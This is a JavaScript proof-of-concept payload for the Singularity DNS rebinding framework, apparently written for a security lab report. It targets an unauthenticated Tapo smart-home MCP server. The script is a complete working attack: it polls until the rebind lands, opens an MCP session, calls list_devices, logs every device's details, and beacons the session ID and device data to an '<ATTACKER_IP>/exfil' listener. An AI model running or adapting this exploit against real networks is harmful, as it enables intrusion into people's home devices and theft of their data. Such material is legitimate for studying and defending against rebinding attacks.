// tapo-discover.js
// Singularity payload — proves DNS rebinding by discovering Tapo devices
// through the unauthenticated tapo-mcp server.
//
// Runs on a page whose origin is  s-...attack.lab:<TARGET_PORT>
// After rebinding, fetches to the same origin hit the tapo-mcp server.

(async () => {
    const accept = 'application/json, text/event-stream';
    const base = `http://${location.host}/`;
    const TAG = '%c[Tapo Rebind PoC]';

    console.log(TAG + ' Payload executing', 'color: cyan; font-weight: bold');
    console.log('  Origin:', location.origin);
    console.log('  Host:  ', location.host);
    console.log('  Polling for target reachability (DNS rebinding in progress)...');

    // --- SSE parser: extract every JSON-RPC object from `data:` lines ---
    function parseSSE(text) {
        const out = [];
        for (const line of text.split('\n')) {
            const t = line.trim();
            if (!t.startsWith('data:')) continue;
            const payload = t.slice(5).trim();
            if (!payload) continue;
            try { out.push(JSON.parse(payload)); } catch (_) { /* partial */ }
        }
        return out;
    }

    // --- Step 1: poll until we reach the TARGET (not the attacker) ---
    const initBody = JSON.stringify({
        jsonrpc: '2.0', id: 1, method: 'initialize',
        params: {
            protocolVersion: '2024-11-05',
            capabilities: {},
            clientInfo: { name: 'rebind-poc', version: '1.0' }
        }
    });

    let sessionId = null;
    let initBodyText = null;
    const maxAttempts = 90; // 90s — "First then second" can take up to ~60s

    for (let i = 1; i <= maxAttempts; i++) {
        try {
            const resp = await fetch(base, {
                method: 'POST',
                cache: 'no-store',
                headers: { 'Content-Type': 'application/json', 'Accept': accept },
                body: initBody
            });

            const sid = resp.headers.get('Mcp-Session-Id');
            const text = await resp.text();
            const looksLikeTarget = !!sid || text.includes('"jsonrpc"');

            if (resp.ok && looksLikeTarget) {
                sessionId = sid;
                initBodyText = text;
                console.log(TAG + ` Rebind succeeded after ${i}s`,
                    'color: lime; font-weight: bold');
                console.log('  Mcp-Session-Id:', sessionId);
                console.log('  Raw initialize response:', text);
                break;
            }
        } catch (_) {
            // still on attacker server or transient network error — keep trying
        }
        await new Promise(r => setTimeout(r, 1000));
    }

    if (!sessionId) {
        console.error(TAG + ' FAILED — rebind did not complete in 90s',
            'color: red; font-weight: bold');
        return;
    }

    // --- Step 2: MCP requires notifications/initialized before tools/call ---
    try {
        await fetch(base, {
            method: 'POST',
            cache: 'no-store',
            headers: {
                'Content-Type': 'application/json',
                'Accept': accept,
                'Mcp-Session-Id': sessionId
            },
            body: JSON.stringify({ jsonrpc: '2.0', method: 'notifications/initialized' })
        });
    } catch (e) {
        console.warn(TAG + ' initialized notification failed (continuing):', e);
    }

    // --- Step 3: call list_devices ---
    let listResult;
    try {
        const resp = await fetch(base, {
            method: 'POST',
            cache: 'no-store',
            headers: {
                'Content-Type': 'application/json',
                'Accept': accept,
                'Mcp-Session-Id': sessionId
            },
            body: JSON.stringify({
                jsonrpc: '2.0', id: 2, method: 'tools/call',
                params: { name: 'list_devices', arguments: {} }
            })
        });
        const text = await resp.text();
        const messages = parseSSE(text);
        const rpc = messages.find(m => m.id === 2 && m.result);
        if (!rpc) throw new Error('No list_devices result in response: ' + text);

        // MCP wraps tool output as content[0].text (a JSON string)
        const inner = rpc.result.content?.[0]?.text;
        listResult = inner ? JSON.parse(inner) : rpc.result;
    } catch (e) {
        console.error(TAG + ' list_devices failed',
            'color: red; font-weight: bold', e);
        return;
    }

    // --- Step 4: report findings in the developer console ---
    const devices    = listResult.devices    || [];
    const unsupported = listResult.unsupported || [];
    const errors     = listResult.errors     || [];
    const all        = [...devices, ...unsupported];

    console.log('%c===== DNS REBINDING ATTACK SUCCESSFUL =====',
        'color: lime; font-size: 16px; font-weight: bold');
    console.log('Target reached at:', base);
    console.log('Total devices discovered:', all.length,
                `(supported: ${devices.length}, unsupported: ${unsupported.length})`);

    if (all.length === 0) {
        console.warn(TAG + ' No devices discovered (empty list).');
    } else {
        console.log('%c--- DISCOVERED DEVICE INFORMATION ---',
            'color: cyan; font-weight: bold');
        all.forEach((dev, i) => {
            console.log(`Device #${i + 1}:`);
            for (const [k, v] of Object.entries(dev)) {
                console.log(`  ${k}:`, v);
            }
            console.log('  Raw object:', dev);
        });
        if (console.table) console.table(all);
    }

    if (errors.length) console.warn(TAG + ' Discovery errors:', errors);

    // --- Step 5 (optional): mirror the result to an attacker listener ---
    // Replace <ATTACKER_IP> with your Singularity VM's IP if you want
    // a copy delivered outside the browser (useful for screenshots in your report).
    try {
        navigator.sendBeacon(
            'http://<ATTACKER_IP>:8080/exfil',
            JSON.stringify({ origin: location.origin, sessionId, devices, unsupported, errors })
        );
    } catch (_) { /* beacon is best-effort */ }
})();